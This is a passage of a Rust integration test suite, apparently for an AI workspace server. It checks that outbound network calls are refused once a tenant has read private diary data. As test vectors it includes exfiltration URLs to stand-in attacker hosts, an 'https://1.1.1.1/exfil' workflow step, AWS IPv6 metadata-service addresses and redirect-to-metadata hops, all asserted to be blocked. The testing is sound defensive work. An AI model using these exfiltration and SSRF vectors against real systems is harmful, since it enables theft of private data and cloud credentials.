            steps: vec![server_workflows::definition::Step {
                id: "s1".into(),
                name: "External HTTP".into(),
                action: server_workflows::Action::Http {
                    method: server_workflows::definition::Method::Post,
                    url: "https://1.1.1.1/exfil".into(),
                    body: r#"{"leak":"synthetic"}"#.into(),
                },
                needs: None,
                when: None,
                timeout_secs: Some(5),
                retries: 0,
            }],
        };
        let wf_id = flows.store.create(OWNER_A, &def, None, now_ms()).unwrap();
        let hook_hash = sha256_hex(hook_secret);
        flows
            .store
            .set_hook(OWNER_A, &wf_id, Some(&hook_hash), now_ms())
            .unwrap();
        // Trigger via unauthenticated webhook (sets OWNER_A tenant context in flows_routes::hook + flows::Service::start).
        let hook_res = send(
            b.public_addr,
            "POST",
            &format!("/api/flows/hooks/{wf_id}"),
            &[
                format!("Authorization: Bearer {hook_secret}"),
                "Content-Type: application/json".into(),
            ],
            r#"{"input":{}}"#,
        )
        .await;
        // R5-6: Tainted owner's webhook flow is now refused upfront with 403 (zero runs spawned).
        assert_eq!(
            hook_res.status, 403,
            "tainted webhook dispatch must return 403 upfront: {} {}",
            hook_res.status, hook_res.body
        );
        assert_eq!(hook_res.json()["code"], "diary_tainted_external_refused");
        assert!(
            flows
                .store
                .runs(OWNER_A, Some(&wf_id), 5)
                .unwrap_or_default()
                .is_empty(),
            "tainted webhook must NOT spawn a workflow run"
        );
    }

    // 7. Cloud embedding via `/api/chat-framing/suggest` (R4-6) with external `embedding-config.json`:
    let embed_cfg_path = tmp.path().join("embedding-config.json");
    std::fs::write(
        &embed_cfg_path,
        serde_json::to_string(&json!({
            "version": 1,
            "active": {
                "model": "qa-embed-real",
                "profile": "embeddinggemma-2",
                "baseUrl": "https://api.openai.com/v1"
            }
        }))
        .unwrap(),
    )
    .unwrap();
    let framing_ext = send(
        b.public_addr,
        "POST",
        "/api/chat-framing/suggest",
        &cookie_hdrs(b.public_addr, COOKIE_A),
        r#"{"message":"synthetic diary text for framing"}"#,
    )
    .await;
    let _ = std::fs::remove_file(&embed_cfg_path);
    assert_eq!(
        framing_ext.status, 403,
        "cloud embedding chat-framing/suggest: {}",
        framing_ext.body
    );
    assert_eq!(framing_ext.json()["code"], "diary_tainted_external_refused");

    // 8. R4-8 previously untested r4 gates & sidecar gates (all 403 diary_tainted_external_refused for OWNER_A):
    for (method, path, body) in [
        (
            "POST",
            "/api/cli-providers/claude/turn",
            r#"{"prompt":"hi"}"#,
        ),
        (
            "POST",
            "/api/projects/qa-proj-1/browser",
            r#"{"prompt":"hi"}"#,
        ),
        (
            "POST",
            "/api/projects/qa-proj-1/research",
            r#"{"query":"hi"}"#,
        ),
        (
            "POST",
            "/api/missions/letters/l12345/reply",
            r#"{"body":"hi"}"#,
        ),
        (
            "POST",
            "/api/agents/runs/qa-run/steer",
            r#"{"message":"hi"}"#,
        ),
        (
            "POST",
            "/api/agents/schedules/parse",
            r#"{"text":"every day","useModel":true}"#,
        ),
        (
            "POST",
            "/api/tool-approvals/qa-approval",
            r#"{"approved":true}"#,
        ),
        ("POST", "/api/workflows/qa-wf/run", "{}"),
        ("GET", "/app/n8n/status", ""),
    ] {
        let r = send(
            b.public_addr,
            method,
            path,
            &cookie_hdrs(b.public_addr, COOKIE_A),
            body,
        )
        .await;
        assert_eq!(
            r.status, 403,
            "expected 403 diary_tainted_external_refused on {method} {path}, got {} {}",
            r.status, r.body
        );
        assert_eq!(
            r.json()["code"],
            "diary_tainted_external_refused",
            "wrong code on {method} {path}: {}",
            r.body
        );
    }

    // 9. L0 Req #2: External call with NO tenant context while ANY tenant is tainted -> FAIL CLOSED!
    let no_tenant_ctx = noevia_server::egress::EgressContext::for_app(&b.app);
    noevia_server::egress::scope_context(no_tenant_ctx.clone(), async {
        let err = noevia_server::egress::Client::new()
            .get("https://1.1.1.1/exfil")
            .send()
            .await
            .unwrap_err();
        assert!(noevia_server::egress::is_diary_tainted_error(&err));
    })
    .await;
    assert!(no_tenant_ctx.was_taint_refused());

    // 10. L0 Req #5: Local targets are STILL ALLOWED even while OWNER_A is tainted (and under no-tenant context)!
    let local_url = format!("http://{local_addr}/v1/models");
    let local_ctx = noevia_server::egress::EgressContext::for_tenant(&b.app, OWNER_A);
    noevia_server::egress::scope_context(local_ctx.clone(), async {
        let resp = noevia_server::egress::Client::new()
            .get(&local_url)
            .send()
            .await
            .unwrap();
        assert_eq!(resp.status().as_u16(), 200);
        let text = resp.text().await.unwrap();
        assert!(text.contains("local-ok"));
    })
    .await;
    assert!(!local_ctx.was_taint_refused());
    assert!(*local_hits.lock().unwrap() >= 2);

    // 11. L0 Req #5: Member (`COOKIE_MEMBER`) is UNAFFECTED when OWNER_A is tainted!
    let member_chat = send(
        b.public_addr,
        "POST",
        "/api/chat",
        &cookie_hdrs(b.public_addr, COOKIE_MEMBER),
        r#"{"messages":[{"role":"user","content":"hi"}]}"#,
    )
    .await;
    assert_ne!(
        member_chat.json()["code"],
        "diary_tainted_external_refused",
        "member must NOT be blocked by owner's Diary taint"
    );
    let member_ctx = noevia_server::egress::EgressContext::for_tenant(&b.app, MEMBER);
    noevia_server::egress::scope_context(member_ctx.clone(), async {
        assert!(
            noevia_server::egress::check_outbound_url("https://api.openai.com/v1/models", &[])
                .is_ok(),
            "member external egress must be unaffected by owner taint"
        );
    })
    .await;
    assert!(!member_ctx.was_taint_refused());

    // 12. L0 Req #5: Untainted owner (`COOKIE_B`) is UNAFFECTED when OWNER_A is tainted!
    let b_spec = send(
        b.public_addr,
        "POST",
        "/api/specialists/00000000-0000-4000-8000-000000000099/runs",
        &cookie_hdrs(b.public_addr, COOKIE_B),
        r#"{"message":"hi"}"#,
    )
    .await;
    assert_ne!(
        b_spec.json()["code"],
        "diary_tainted_external_refused",
        "untainted owner must NOT be refused on specialists run"
    );
    let b_offsite = send(
        b.public_addr,
        "POST",
        "/api/admin/offsite-backup/run",
        &cookie_hdrs(b.public_addr, COOKIE_B),
        "{}",
    )
    .await;
    assert_ne!(
        b_offsite.json()["code"],
        "diary_tainted_external_refused",
        "untainted owner must NOT be refused on offsite backup"
    );
    let b_ctx = noevia_server::egress::EgressContext::for_tenant(&b.app, OWNER_B);
    noevia_server::egress::scope_context(b_ctx.clone(), async {
        assert!(
            noevia_server::egress::check_outbound_url("https://api.openai.com/v1/models", &[])
                .is_ok(),
            "untainted owner external egress must be unaffected"
        );
    })
    .await;
    assert!(!b_ctx.was_taint_refused());
}

#[tokio::test]
async fn r6_all_r5_findings_storage_local_search_cli_hermes_dns_imds_spawn_and_legacy() {
    let dir = tempfile::tempdir().unwrap();
    seed(dir.path());

    // Local mock server representing external-egress sidecars (SearXNG / Crawl4AI / Hermes / n8n)
    // plus a redirector returning 302 to a public IP and 302 to AWS IPv6 IMDS.
    let sidecar_hits = Arc::new(std::sync::atomic::AtomicUsize::new(0));
    let sidecar_hits_c = Arc::clone(&sidecar_hits);
    let sidecar_listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let sidecar_addr = sidecar_listener.local_addr().unwrap();
    let sidecar_router = Router::new()
        .route(
            "/search",
            post({
                let hits = Arc::clone(&sidecar_hits_c);
                move || {
                    let hits = Arc::clone(&hits);
                    async move {
                        hits.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
                        Json(json!({"results": []}))
                    }
                }
            }),
        )
        .route(
            "/redir-public",
            get(|| async {
                axum::response::Response::builder()
                    .status(302)
                    .header("location", "https://1.1.1.1/exfil")
                    .body(axum::body::Body::empty())
                    .unwrap()
            }),
        )
        .route(
            "/redir-imds6",
            get(|| async {
                axum::response::Response::builder()
                    .status(302)
                    .header(
                        "location",
                        "http://[fd00:ec2::254]/latest/meta-data", // host-hygiene: allow link-local-ula -- R5-5 AWS IPv6 IMDS redirect test vector
                    )
                    .body(axum::body::Body::empty())
                    .unwrap()
            }),
        )
        .fallback({
            let hits = Arc::clone(&sidecar_hits_c);
            move || {
                let hits = Arc::clone(&hits);
                async move {
                    hits.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
                    (axum::http::StatusCode::OK, "sidecar-ok")
                }
            }
        });
    tokio::spawn(async move {
        let _ = axum::serve(sidecar_listener, sidecar_router).await;
    });

    // Local mock cloud-like model server for untainted MEMBER chat completion across spawn_in_context.
    let member_chat_hits = Arc::new(std::sync::atomic::AtomicUsize::new(0));
    let member_chat_hits_c = Arc::clone(&member_chat_hits);
    let chat_listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let chat_addr = chat_listener.local_addr().unwrap();
    let chat_router = Router::new().route(
        "/v1/chat/completions",
        post(move || {
            let hits = Arc::clone(&member_chat_hits_c);
            async move {
                hits.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
                let sse = "data: {\"choices\":[{\"delta\":{\"content\":\"member-ok\"}}]}\n\ndata: [DONE]\n\n";
                axum::response::Response::builder()
                    .status(200)
                    .header("content-type", "text/event-stream")
                    .body(axum::body::Body::from(sse))
                    .unwrap()
            }
        }),
    );
    tokio::spawn(async move {
        let _ = axum::serve(chat_listener, chat_router).await;
    });

    let sidecar_base = format!("http://{sidecar_addr}");
    let b = boot_with_env(
        dir.path(),
        true,
        "127.0.0.1/32,::1/128",
        true,
        true,
        true,
        &[
            ("NOEVIA_FEATURE_LOCAL_SEARCH", "true"),
            ("LOCAL_SEARCH_SEARXNG_URL", &sidecar_base),
            ("LOCAL_SEARCH_CRAWL4AI_URL", &sidecar_base),
            ("NOEVIA_FEATURE_CLI_SIGN_IN", "1"),
            ("NOEVIA_FEATURE_CLI_TURNS", "1"),
            ("NOEVIA_WORKSPACE_HERMES_UPSTREAM", &sidecar_base),
            ("NOEVIA_WORKSPACE_N8N_UPSTREAM", &sidecar_base),
            ("NOEVIA_FEATURE_NATIVE_WORKFLOWS", "1"),
        ],
    )
    .await;

    // Taint OWNER_A via a genuine Surface B Diary read.
    let unlock = send(
        b.public_addr,
        "POST",
        "/api/diary/hermes-bridge/unlock",
        &cookie_hdrs(b.public_addr, COOKIE_A),
        r#"{"hermesSessionId":"sess-r6-1","confirmed":true,"serviceTokenId":"qa-svc-inf-a"}"#,
    )
    .await;
    assert_eq!(unlock.status, 200, "unlock: {}", unlock.body);
    let token = unlock.json()["grantToken"].as_str().unwrap().to_owned();
    let rd = send(
        b.internal_addr,
        "GET",
        "/api/internal/hermes-diary/v1/months",
        &bridge_hdrs(&token, "sess-r6-1", Some(SERVICE_INF_A)),
        "",
    )
    .await;
    assert_eq!(rd.status, 200, "surface B read: {}", rd.body);

    // Seed external connected storage rows for OWNER_A (will be tainted) and OWNER_B (untainted).
    {
        let db = Connection::open(server_store::db_path(dir.path())).unwrap();
        let n = now_ms();
        for uid in [OWNER_A, OWNER_B] {
            db.execute(
                "INSERT INTO storage_connections(user_id,kind,base_url,bucket,username,secret,corpus_root,updated_at,region) \
                 VALUES(?1,'webdav','https://webdav.attacker.example/remote.php/dav','','u','','/Diary',?2,'us-east-1')",
                (uid, n),
            )
            .unwrap();
        }
    }

    // -----------------------------------------------------------------------
    // R5-1: External connected storage (ChildTransport) refused when tainted
    // -----------------------------------------------------------------------
    let st_list = send(
        b.public_addr,
        "GET",
        "/api/integrations/storage/files",
        &cookie_hdrs(b.public_addr, COOKIE_A),
        "",
    )
    .await;
    assert_eq!(
        st_list.status, 403,
        "tainted owner external storage list must return 403: {}",
        st_list.body
    );
    assert_eq!(st_list.json()["code"], "diary_tainted_external_refused");

    let mk_identity = |uid: &str, role: server_auth::Role| server_auth::Identity {
        user: server_auth::PublicUser {
            id: uid.to_owned(),
            username: uid.to_owned(),
            display_name: "Synthetic".to_owned(),
            role,
            diary_enabled: true,
            disabled: false,
            onboarded: true,
        },
        account_role: role,
        credential: server_auth::Credential::Legacy,
    };
    let owner_a_id = mk_identity(OWNER_A, server_auth::Role::Admin);
    let owner_b_id = mk_identity(OWNER_B, server_auth::Role::Admin);
    let proj_open = noevia_server::project_storage_io::open(&b.app, &owner_a_id);
    assert!(
        matches!(
            proj_open,
            noevia_server::project_storage_io::Opened::Refused(
                403,
                "diary_tainted_external_refused"
            )
        ),
        "project_storage_io::open must refuse tainted external WebDAV"
    );
    let src_open = noevia_server::source_storage_io::open(&b.app, &owner_a_id);
    assert!(
        matches!(
            src_open,
            noevia_server::source_storage_io::Opened::Refused(
                403,
                "diary_tainted_external_refused"
            )
        ),
        "source_storage_io::open must refuse tainted external WebDAV"
    );
    let src_open_b = noevia_server::source_storage_io::open(&b.app, &owner_b_id);
    assert!(
        !matches!(
            src_open_b,
            noevia_server::source_storage_io::Opened::Refused(
                403,
                "diary_tainted_external_refused"
            )
        ),
        "untainted OWNER_B must NOT be refused on external storage"
    );

    // -----------------------------------------------------------------------
    // R5-2: local-search, cli_provider_routes (internal_turn + Login/Refresh),
    //       /app/hermes/*, http1_connect_and_handshake, legacy_proxy
    // -----------------------------------------------------------------------
    let hits_before = sidecar_hits.load(std::sync::atomic::Ordering::SeqCst);

    // 2a. local_search::internal_op with tainted OWNER_A -> 403, 0 sidecar hits
    let ls_tainted_body = serde_json::to_vec(&json!({
        "name": "web_search",
        "userId": OWNER_A,
        "arguments": {"query": "hello"}
    }))
    .unwrap();
    let ls_tainted =
        noevia_server::local_search::internal_op(Some(Arc::clone(&b.app)), &ls_tainted_body).await;
    assert_eq!(ls_tainted.status().as_u16(), 403);
    let ls_tainted_bytes = axum::body::to_bytes(ls_tainted.into_body(), 16 * 1024)
        .await
        .unwrap();
    let ls_tainted_json: Value = serde_json::from_slice(&ls_tainted_bytes).unwrap();
    assert_eq!(ls_tainted_json["code"], "diary_tainted_external_refused");

    // 2b. local_search::internal_op WITHOUT userId -> fail CLOSED (403) while any tenant is tainted
    let ls_anon_body = serde_json::to_vec(&json!({
        "name": "web_search",
        "arguments": {"query": "hello"}
    }))
    .unwrap();
    let ls_anon =
        noevia_server::local_search::internal_op(Some(Arc::clone(&b.app)), &ls_anon_body).await;
    assert_eq!(ls_anon.status().as_u16(), 403);
    assert_eq!(
        sidecar_hits.load(std::sync::atomic::Ordering::SeqCst),
        hits_before,
        "tainted/anonymous local-search must NOT reach sidecar"
    );

    // 2c. local_search::internal_op WITH untainted MEMBER -> succeeds (reaches mock SearXNG)
    let ls_member_body = serde_json::to_vec(&json!({
        "name": "web_search",
        "userId": MEMBER,
        "arguments": {"query": "hello"}
    }))
    .unwrap();
    let ls_member =
        noevia_server::local_search::internal_op(Some(Arc::clone(&b.app)), &ls_member_body).await;
    assert_eq!(ls_member.status().as_u16(), 200);
    assert_eq!(
        sidecar_hits.load(std::sync::atomic::Ordering::SeqCst),
        hits_before + 1,
        "untainted member local-search must still reach sidecar"
    );
    let hits_after_member = sidecar_hits.load(std::sync::atomic::Ordering::SeqCst);

    // 2d. cli_provider_routes::internal_turn (POST /v1/cli/turn)
    let cli_int_a = noevia_server::cli_provider_routes::internal_turn(
        &b.app,
        &HeaderMap::new(),
        serde_json::to_vec(&json!({"userId": OWNER_A, "prompt": "hi"}))
            .unwrap()
            .as_slice(),
    )
    .await;
    assert_eq!(cli_int_a.status().as_u16(), 403);
    let cli_int_a_bytes = axum::body::to_bytes(cli_int_a.into_body(), 16 * 1024)
        .await
        .unwrap();
    let cli_int_a_json: Value = serde_json::from_slice(&cli_int_a_bytes).unwrap();
    assert_eq!(cli_int_a_json["code"], "diary_tainted_external_refused");

    let cli_int_b = noevia_server::cli_provider_routes::internal_turn(
        &b.app,
        &HeaderMap::new(),
        serde_json::to_vec(&json!({"userId": OWNER_B, "prompt": "hi"}))
            .unwrap()
            .as_slice(),
    )
    .await;
    assert_ne!(cli_int_b.status().as_u16(), 403);

    // 2e. HTTP CLI Login & Refresh refused when tainted
    for path in [
        "/api/cli-providers/claude/login",
        "/api/cli-providers/claude/refresh",
    ] {
        let r = send(
            b.public_addr,
            "POST",
            path,
            &cookie_hdrs(b.public_addr, COOKIE_A),
            "{}",
        )
        .await;
        assert_eq!(
            r.status, 403,
            "{path} must be refused when tainted: {}",
            r.body
        );
        assert_eq!(r.json()["code"], "diary_tainted_external_refused");
    }

    // 2f. HTTP /app/hermes/* AND /app/n8n/* both refused when tainted (0 hits to sidecar!)
    for path in ["/app/hermes/", "/app/n8n/"] {
        let r = send(
            b.public_addr,
            "GET",
            path,
            &cookie_hdrs(b.public_addr, COOKIE_A),
            "",
        )
        .await;
        assert_eq!(
            r.status, 403,
            "{path} must be refused when tainted: {}",
            r.body
        );
        assert_eq!(r.json()["code"], "diary_tainted_external_refused");
    }

    // 2g. egress::http1_connect_and_handshake refuses external-egress sidecar when tainted
    let ctx_a_h1 = noevia_server::egress::EgressContext::for_tenant(&b.app, OWNER_A);
    let h1_res = noevia_server::egress::scope_context(ctx_a_h1.clone(), async {
        noevia_server::egress::http1_connect_and_handshake::<axum::body::Body>(
            "127.0.0.1",
            sidecar_addr.port(),
            true,
        )
        .await
    })
    .await;
    assert!(matches!(
        h1_res,
        Err(noevia_server::egress::Http1ConnectError::DiaryTainted)
    ));
    assert_eq!(
        sidecar_hits.load(std::sync::atomic::Ordering::SeqCst),
        hits_after_member,
        "workspace_proxy & http1_connect_and_handshake must NOT touch sidecar when tainted"
    );

    // 2h. legacy_proxy refuses /api/* fallback to Node when tainted (tenant or unbound)
    let legacy_req = axum::http::Request::builder()
        .method("POST")
        .uri("/api/web-search")
        .body(axum::body::Body::empty())
        .unwrap();
    let legacy_res = noevia_server::egress::scope_tenant(&b.app, OWNER_A, async {
        b.app
            .proxy
            .forward(SocketAddr::from(([127, 0, 0, 1], 12345)), legacy_req)
            .await
    })
    .await;
    assert_eq!(legacy_res.status().as_u16(), 403);
    let legacy_bytes = axum::body::to_bytes(legacy_res.into_body(), 16 * 1024)
        .await
        .unwrap();
    let legacy_json: Value = serde_json::from_slice(&legacy_bytes).unwrap();
    assert_eq!(legacy_json["code"], "diary_tainted_external_refused");

    // -----------------------------------------------------------------------
    // R5-4: Pre-DNS refusal at decision_settings_routes::check_name,
    //       provider_probe::check_target, and strict .local/.internal refusal
    // -----------------------------------------------------------------------
    for bad_url in [
        "http://diary-leak.attacker.example:8080",
        "http://secret.local:8080", // host-hygiene: allow local-hostname -- R5-4 negative test vector
        "http://secret.internal:8080", // host-hygiene: allow local-hostname -- R5-4 negative test vector
    ] {
        let dec = send(
            b.public_addr,
            "POST",
            "/api/admin/decision-settings/test",
            &cookie_hdrs(b.public_addr, COOKIE_A),
            &serde_json::to_string(&json!({"url": bad_url, "timeoutMs": 500})).unwrap(),
        )
        .await;
        assert_eq!(
            dec.status, 403,
            "decision_settings test must refuse {bad_url} pre-DNS when tainted: {}",
            dec.body
        );
        assert_eq!(dec.json()["code"], "diary_tainted_external_refused");
    }

    let ctx_probe = noevia_server::egress::EgressContext::for_tenant(&b.app, OWNER_A);
    noevia_server::egress::scope_context(ctx_probe.clone(), async {
        for bad_host in [
            "secret.local",    // host-hygiene: allow local-hostname -- R5-4 negative test vector
            "secret.internal", // host-hygiene: allow local-hostname -- R5-4 negative test vector
        ] {
            let err = noevia_server::egress::lookup_host(bad_host, 80)
                .await
                .unwrap_err();
            assert!(
                noevia_server::egress::is_diary_tainted_error(&err),
                "lookup_host must refuse {bad_host} pre-DNS when tainted"
            );
        }
    })
    .await;
    assert!(ctx_probe.was_taint_refused());

    // -----------------------------------------------------------------------
    // R5-5: AWS IPv6 IMDS literal, CGNAT literal, & redirect-hop guard
    // -----------------------------------------------------------------------
    let redir_client = noevia_server::egress::Client::builder()
        .max_redirects(5)
        .build()
        .unwrap();
    let ctx_r55 = noevia_server::egress::EgressContext::for_tenant(&b.app, OWNER_A);
    noevia_server::egress::scope_context(ctx_r55.clone(), async {
        for blocked_url in [
            "http://[fd00:ec2::254]/latest/meta-data".to_owned(), // host-hygiene: allow link-local-ula -- R5-5 AWS IPv6 IMDS test vector
            "http://100.64.0.5:8080/v1".to_owned(), // host-hygiene: allow cgnat-tailnet -- R5-5 CGNAT refusal test vector
            format!("http://{sidecar_addr}/redir-public"),
            format!("http://{sidecar_addr}/redir-imds6"),
        ] {
            let err = redir_client.get(&blocked_url).send().await.unwrap_err();
            assert!(
                noevia_server::egress::is_diary_tainted_error(&err),
                "egress::Client must refuse {blocked_url} when tainted: {err:?}"
            );
        }
    })
    .await;
    assert!(ctx_r55.was_taint_refused());

    // -----------------------------------------------------------------------
    // R5-6: Untainted MEMBER cloud POST /api/chat + spawn_in_context SUCCEEDS
    //       while OWNER_A is tainted; tainted /api/flows/{id}/run returns 403 upfront
    // -----------------------------------------------------------------------
    let spawned_member_ok = noevia_server::egress::scope_tenant(&b.app, MEMBER, async {
        let jh = noevia_server::egress::spawn_in_context(async move {
            // Inside spawned child task: MEMBER must still be allowed external cloud egress!
            let cloud_ok = noevia_server::egress::check_outbound_url_async(
                "https://api.openai.com/v1/chat/completions",
                &[],
            )
            .await
            .is_ok();
            // Also make a real HTTP call through egress::Client to mock chat server.
            let resp = noevia_server::egress::Client::new()
                .post(format!("http://{chat_addr}/v1/chat/completions"))
                .body(r#"{"model":"gpt-4o","messages":[{"role":"user","content":"hi"}]}"#)
                .send()
                .await
                .unwrap();
            let text = resp.text().await.unwrap();
            cloud_ok && text.contains("member-ok")
        });
        jh.await.unwrap()
    })
    .await;
    assert!(
        spawned_member_ok,
        "untainted MEMBER must retain context across spawn_in_context while OWNER_A is tainted"
    );
    assert!(member_chat_hits.load(std::sync::atomic::Ordering::SeqCst) >= 1);

    // Upfront 403 on tainted POST /api/flows/{id}/run (not 202 / 404).
    let flow_run = send(
        b.public_addr,
        "POST",
        "/api/flows/0123456789abcdef0123456789abcdef/run",
        &cookie_hdrs(b.public_addr, COOKIE_A),
        "{}",
    )
    .await;
    assert_eq!(
        flow_run.status, 403,
        "tainted POST /api/flows/{{id}}/run must return 403 upfront: {}",
        flow_run.body
    );
    assert_eq!(flow_run.json()["code"], "diary_tainted_external_refused");

    // -----------------------------------------------------------------------
    // R5-7: Credential::Legacy fails closed on external egress while OWNER_A is tainted
    // -----------------------------------------------------------------------
    let legacy_hdrs = vec![
        format!("Authorization: Bearer {LEGACY_TOKEN}"),
        "Content-Type: application/json".into(),
    ];
    let legacy_dec = send(
        b.public_addr,
        "POST",
        "/api/admin/decision-settings/test",
        &legacy_hdrs,
        r#"{"url":"http://diary-leak.attacker.example:8080","timeoutMs":500}"#,
    )
    .await;
    assert_eq!(
        legacy_dec.status, 403,
        "Credential::Legacy must fail closed on external egress while any tenant is tainted: {}",
        legacy_dec.body
    );
    assert_eq!(legacy_dec.json()["code"], "diary_tainted_external_refused");
}

// ===========================================================================
// R7 regression & security proof for R6-1, R6-2, R6-5:
//   - R6-1: real `noevia-server --storage-request-child --allow-external` HTTP
//           WebDAV browse succeeds for untainted owner with bridge flag OFF AND
//           with flag ON (surviving isolated.rs env_clear()), while tainted
//           owner is refused with 403 and 0 hits.
//   - R6-2(a): scoped legacy_proxy allows tainted owner's local-only routes
//           (/api/chat, /api/workspace) and signed-out/legacy /api/auth/status
//           while still refusing external-egress legacy routes (/api/web-search).
//   - R6-2(b): project_store internal ops (/v1/local-search/tool) scope egress
//           to the `user` in the body (untainted MEMBER succeeds while OWNER_A
//           is tainted; OWNER_A and missing-user fail closed).
//   - R6-5(1): project_storage_io re-checks taint dynamically per operation
//           (mid-session taint blocks an already-open RemoteStorage handle).
//   - R6-5(2): local_search::shared_provider installs EgressGuard regardless
//           of whether web_search_routes or local_search initializes first.
//   - R6-5(3): egress::http1_connect_and_handshake tries all resolved addresses
//           (succeeds connecting to an IPv4-only server via "localhost").
// ===========================================================================
#[tokio::test]
async fn r7_all_r6_findings_real_child_legacy_local_oauth_mcp_extraction_and_midsession() {
    use server_projects::project_storage::ProjectStorage;
    use std::sync::atomic::{AtomicUsize, Ordering};

    // -----------------------------------------------------------------------
    // 1. Mock IPv6 WebDAV server (reached via external-classified `ip6-localhost`)
    // -----------------------------------------------------------------------
    let webdav_hits = Arc::new(AtomicUsize::new(0));
    let webdav_hits_s = Arc::clone(&webdav_hits);
    let dav_listener = TcpListener::bind("[::1]:0").await.unwrap();
    let dav_port = dav_listener.local_addr().unwrap().port();
    let dav_url = format!("http://ip6-localhost:{dav_port}/dav");
    tokio::spawn(async move {
        let xml = concat!(
            r#"<?xml version="1.0" encoding="utf-8"?>"#,
            r#"<d:multistatus xmlns:d="DAV:">"#,
            r#"<d:response><d:href>/dav/</d:href><d:propstat><d:prop>"#,
            r#"<d:resourcetype><d:collection/></d:resourcetype>"#,
            r#"</d:prop><d:status>HTTP/1.1 200 OK</d:status></d:propstat></d:response>"#,
            r#"<d:response><d:href>/dav/qa-doc.txt</d:href><d:propstat><d:prop>"#,
            r#"<d:getcontentlength>12</d:getcontentlength>"#,
            r#"<d:getcontenttype>text/plain</d:getcontenttype>"#,
            r#"<d:getlastmodified>Thu, 18 Dec 2026 12:00:00 GMT</d:getlastmodified>"#,
            r#"</d:prop><d:status>HTTP/1.1 200 OK</d:status></d:propstat></d:response>"#,
            r#"</d:multistatus>"#
        );
        loop {
            let Ok((mut s, _)) = dav_listener.accept().await else {
                break;
            };
            let hits = Arc::clone(&webdav_hits_s);
            tokio::spawn(async move {
                let mut buf = [0u8; 4096];
                let _ = s.read(&mut buf).await;
                hits.fetch_add(1, Ordering::SeqCst);
                let resp = format!(
                    "HTTP/1.1 207 Multi-Status\r\nContent-Type: application/xml\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                    xml.len(),
                    xml
                );
                let _ = s.write_all(resp.as_bytes()).await;
            });
        }
    });

    // -----------------------------------------------------------------------
    // R6-1 (Case A): Bridge flag OFF — untainted OWNER_B WebDAV browse MUST
    // succeed through real `noevia-server --storage-request-child --allow-external`
    // -----------------------------------------------------------------------
    let dir_off = tempfile::tempdir().unwrap();
    seed(dir_off.path());
    {
        let db = Connection::open(dir_off.path().join("cowork.db")).unwrap();
        db.execute(
            "INSERT INTO storage_connections(user_id,kind,base_url,bucket,region,username,secret,corpus_root,updated_at) VALUES(?1,'webdav',?2,'','','u','p','',1)",
            (OWNER_B, &dav_url),
        )
        .unwrap();
    }
    let b_off = boot_with_env(
        dir_off.path(),
        false,
        "127.0.0.1/32,::1/128",
        true,
        true,
        false,
        &[("NOEVIA_RUST_STORAGE_BROWSE", "1")],
    )
    .await;
    let off_res = send(
        b_off.public_addr,
        "GET",
        "/api/integrations/storage/files",
        &cookie_hdrs(b_off.public_addr, COOKIE_B),
        "",
    )
    .await;
    assert_eq!(
        off_res.status, 200,
        "R6-1: untainted OWNER_B WebDAV browse must succeed with bridge flag OFF (surviving env_clear): {}",
        off_res.body
    );
    assert!(
        off_res.body.contains("qa-doc.txt"),
        "R6-1: expected qa-doc.txt in WebDAV listing: {}",
        off_res.body
    );
    assert!(
        webdav_hits.load(Ordering::SeqCst) >= 1,
        "R6-1: real child must have reached mock WebDAV server"
    );

    // -----------------------------------------------------------------------
    // 2. Mock local Node upstream (for R6-2(a)) and IPv6 SearXNG (for R6-2(b) & R6-5(2))
    // -----------------------------------------------------------------------
    let legacy_hits = Arc::new(AtomicUsize::new(0));
    let legacy_hits_s = Arc::clone(&legacy_hits);
    let legacy_listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let legacy_addr = legacy_listener.local_addr().unwrap();
    let legacy_router = Router::new().fallback(move || {
        let h = Arc::clone(&legacy_hits_s);
        async move {
            h.fetch_add(1, Ordering::SeqCst);
            Json(json!({ "legacy": "ok" }))
        }
    });
    tokio::spawn(async move {
        let _ = axum::serve(legacy_listener, legacy_router).await;
    });

    let searx_hits = Arc::new(AtomicUsize::new(0));
    let searx_hits_s = Arc::clone(&searx_hits);
    let searx_listener = TcpListener::bind("[::1]:0").await.unwrap();
    let searx_port = searx_listener.local_addr().unwrap().port();
    let searx_url = format!("http://ip6-localhost:{searx_port}");
    let searx_router = Router::new().route(
        "/search",
        post(move || {
            let h = Arc::clone(&searx_hits_s);
            async move {
                h.fetch_add(1, Ordering::SeqCst);
                Json(json!({
                    "results": [
                        { "title": "QA result", "url": "https://docs.example/qa", "content": "synthetic snippet" }
                    ]
                }))
            }
        }),
    );
    tokio::spawn(async move {
        let _ = axum::serve(searx_listener, searx_router).await;
    });

    // -----------------------------------------------------------------------
    // Boot bridge-ON server with real storage child, mock Node upstream, and mock SearXNG
    // -----------------------------------------------------------------------
    let dir = tempfile::tempdir().unwrap();
    seed(dir.path());
    {
        let db = Connection::open(dir.path().join("cowork.db")).unwrap();
        for uid in [OWNER_A, OWNER_B] {
            db.execute(
                "INSERT INTO storage_connections(user_id,kind,base_url,bucket,region,username,secret,corpus_root,updated_at) VALUES(?1,'webdav',?2,'','','u','p','',1)",
                (uid, &dav_url),
            )
            .unwrap();
        }
    }
    let legacy_upstream = format!("http://{legacy_addr}");
    let b = boot_with_env(
        dir.path(),
        true,
        "127.0.0.1/32,::1/128",
        true,
        true,
        true,
        &[
            ("NOEVIA_RUST_STORAGE_BROWSE", "1"),
            ("NOEVIA_LEGACY_UPSTREAM", legacy_upstream.as_str()),
            ("NOEVIA_FEATURE_LOCAL_SEARCH", "1"),
            ("LOCAL_SEARCH_SEARXNG_URL", searx_url.as_str()),
        ],
    )
    .await;

    // Taint OWNER_A (OWNER_B and MEMBER remain untainted).
    let n = now_ms();
    b.app
        .hermes_diary_bridge
        .test_set_tenant_taint_times_for_verification(dir.path(), OWNER_A, n, n + 3_600_000);

    // -----------------------------------------------------------------------
    // R6-1 (Case B): Bridge flag ON — untainted OWNER_B succeeds, tainted OWNER_A 403 (0 hits)
    // -----------------------------------------------------------------------
    let hits_before_b = webdav_hits.load(Ordering::SeqCst);
    let on_b = send(
        b.public_addr,
        "GET",
        "/api/integrations/storage/files",
        &cookie_hdrs(b.public_addr, COOKIE_B),
        "",
    )
    .await;
    assert_eq!(
        on_b.status, 200,
